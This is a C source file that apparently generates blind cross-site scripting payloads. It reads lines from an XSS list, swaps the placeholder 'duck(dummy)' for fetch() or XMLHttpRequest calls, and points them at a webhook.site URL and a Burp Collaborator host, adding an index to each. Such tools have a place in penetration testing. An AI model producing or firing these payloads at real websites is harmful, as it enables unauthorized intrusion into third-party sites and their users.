#include <stdio.h>
#include <stdbool.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <unistd.h>

#include "./get_next_line/get_next_line.h"


typedef enum {
    SUCCES,
    FAILED
} exit_code;

// typedef struct s_config {

    



// }   t_config;

// exit_code loop() {

//     int test = -1;

//     while(true) {
//         scanf("%d", &test);
//         if (test)
//             break;

//     }

//     return (SUCCES);
// }

static char	*fill(int nb, long int nbr, int size)
{
	char	*str;

	if (nb == 0)
	{
		str = (char *)malloc(sizeof(char) * 2);
		if (!str)
			return (NULL);
		str[0] = '0';
		str[1] = '\0';
		return (str);
	}
	str = (char *)malloc(sizeof(char) * size);
	if (!str)
		return (NULL);
	str[size - 1] = '\0';
	size -= 2;
	while (nbr)
	{
		str[size--] = nbr % 10 + '0';
		nbr /= 10;
	}
	if (size == 0 && nb < 0)
		str[size] = '-';
	return (str);
}

static int	mal_size(int nb, long int nbr, int size)
{
	if (nb < 0)
		size += 2;
	else
		size += 1;
	while (nbr)
	{
		size++;
		nbr /= 10;
	}
	return (size);
}

char	*ft_itoa(int nb)
{
	long int	nbr;

	nbr = nb;
	if (nb < 0)
		nbr *= -1;
	return (fill(nb, nbr, mal_size(nb, nbr, 0)));
}

char	*ft_strjoin(char const *s1, char const *s2)
{
	char	*str;
	char	*result;

	if (s1 == NULL || s2 == NULL)
		return (NULL);
	str = (char *)malloc(sizeof(char) * (strlen(s1) + strlen(s2) + 1));
	if (!str)
		return (NULL);
	result = str;
	while (*s1)
		*str++ = *s1++;
	while (*s2)
		*str++ = *s2++;
	*str = '\0';
	return (result);
}

// ==================================================================================================

char *format_adress(char *line, int *index) {
    // https://webhook.site/38c0cc6a-2831-47fd-98c1-e452a51d373a
    char *num_string = ft_itoa(*index);
    char *tmp = ft_strjoin(line, "?index=");
    
    char *ret = ft_strjoin(tmp, num_string);

    free(tmp);
    free(num_string);
    return ret;
}

char *format_function(char *adress, char *function_start, char *function_end) {
    char *begin = ft_strjoin(function_start, adress);

    char *final = ft_strjoin(begin, function_end);

    free(begin);
    return (final);
}

// ==================================================================================================

char *line_function_adress(char *adress,int *index, char *function_start, char *function_end) {
    char *line_adress = format_adress(adress, index);

    char *line_function = format_function(line_adress, function_start, function_end);
    free(line_adress);
    return line_function;
}

char *line_full(char *line_start, char *line_function, char *line_end) {
    char *tmp = ft_strjoin(line_start, line_function);

    char *next = ft_strjoin(tmp, line_end);
    free(tmp);
    return next;
}

void    line_traitement(int fd, char *line, int *index){
	const char	*marker = "duck(dummy)";
	char		*marker_pos = strstr(line, marker);

	if (!marker_pos)
	{
		write(fd, line, strlen(line));
		return;
	}

	char *line_start = strndup(line, (size_t)(marker_pos - line));
	char *line_end = marker_pos + strlen(marker);
	if (!line_start)
		return;
    // ======================== WEB HOOK SITE + FETCH

    char *line_function = line_function_adress("https://webhook.site/38c0cc6a-2831-47fd-98c1-e452a51d373a", index, "fetch('", "')");
    char *buffer = line_full(line_start, line_function, line_end);
    
    write(fd, buffer, strlen(buffer));
    free(line_function);
    free(buffer);
	(*index)++;
    
    // ======================== BURP COLLAB + FETCH
    line_function = line_function_adress("https://vq92nx6p3m7z8v1v0w9x8y7z6a5b4c.oastify.com", index, "fetch('", "')");
    buffer = line_full(line_start, line_function, line_end);

    write(fd, buffer, strlen(buffer));
    free(line_function);
    free(buffer);
	(*index)++;

    // ======================== WEB HOOK SITE + XMLR

    line_function = line_function_adress("https://webhook.site/38c0cc6a-2831-47fd-98c1-e452a51d373a", index, "var xhr=new XMLHttpRequest();\
xhr.open('GET','", "',true);xhr.send();");
    buffer = line_full(line_start, line_function, line_end);
    
    write(fd, buffer, strlen(buffer));
    free(line_function);
    free(buffer);
	(*index)++;
    
    // ======================== BURP COLLAB  + XMLR
	line_function = line_function_adress("https://vq92nx6p3m7z8v1v0w9x8y7z6a5b4c.oastify.com", index, "var xhr=new XMLHttpRequest();\
xhr.open('GET','", "',true);xhr.send();");
    buffer = line_full(line_start, line_function, line_end);
    
    write(fd, buffer, strlen(buffer));
    free(line_function);
    free(buffer);
	(*index)++;


    free(line_start);
}



void    file_iterate(char *file_in, char *file_out) {
    int	fd_in;
    int	fd_out;
	int index = 1;


	char *line;

	fd_in = open(file_in, O_RDONLY); // read
	if (fd_in < 0)
		return;
	fd_out = open(file_out,  O_WRONLY | O_CREAT | O_TRUNC, 0644); // write
	if (fd_out < 0)
	{
		close(fd_in);
		return;
	}

	for(int i = 0; 1; i++)
	{
		line = get_next_line(fd_in);
        if (!line)
            break ;

		line_traitement(fd_out, line, &index);
        
		free(line);
	}

	close(fd_in);
	close(fd_out);
}

// ==================================================================================================

int     main(void) {

    file_iterate("./lists_xss/function(ip).txt", "./output_list.txt");

    return (SUCCES);
}